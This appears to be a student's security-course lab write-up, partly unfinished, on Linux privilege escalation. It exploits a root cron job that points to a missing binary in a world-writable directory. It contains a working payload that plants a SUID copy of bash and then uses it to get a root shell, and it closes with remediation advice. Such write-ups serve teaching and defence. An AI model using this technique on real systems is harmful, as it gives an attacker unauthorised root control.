## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-7-%E2%80%90-Linux-Privilege-Escalation)

# Discovery
<img width="682" height="197" alt="image" src="https://github.com/user-attachments/assets/dd631605-e725-4d01-bfca-de22872de1e3" />

```
cat /etc/cron.d/lab-agent        # */5 * * * * root /opt/lab/bin/agent
*/5 * * * * root /opt/lab/bin/agent

ls -la /opt/lab/bin/agent        # No such file or directory
ls: cannot access '/opt/lab/bin/agent': No such file or directory

ls -ld /opt/lab/bin              # drwxrwxrwx → I can CREATE it
drwxrwxrwx 2 root root 4096 Mar  5 09:12 /opt/lab/bin
```

***
**SCRENNSHOT**
***

TABLE HERE

# Exploitation
<img width="686" height="203" alt="image" src="https://github.com/user-attachments/assets/2a59e261-081d-42df-ab60-e66f7c64e0c6" />

Step 1: Create the file the scheduler expects. 
* The heredoc (cat > file <<'EOF') creates /opt/lab/bin/agent and fills it with the payload; the quotes in 'EOF' keep the shell from touching $ signs inside.

```
cat > /opt/lab/bin/agent <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /opt/lab/bin/agent
```

***
**SCREENSHOT**
***

TABLE HERE

## Step 2: Wait ≤5 minutes for the */5 cron schedule, then:
```
/tmp/rootshell -p    # bash keeps euid 0 with -p
id                   # uid=0(root)
uid=0(root) gid=0(root) groups=0(root)
```
***
**SCREENSHOT**
***

## Proof
* id prints uid=0(root); the fire-and-forget variant id > /tmp/pwned_4 produces a root-owned /tmp/pwned_4 you can confirm with ls -la /tmp/pwned_4.

<img width="699" height="228" alt="image" src="https://github.com/user-attachments/assets/cfb46fe3-07bc-4099-80e4-3533e6827448" />

## Remediation
* Every binary referenced by cron must live in a root-only-writable directory, and monitoring should alert on schedule entries that reference missing files - a dangling reference is a live risk, not a typo.











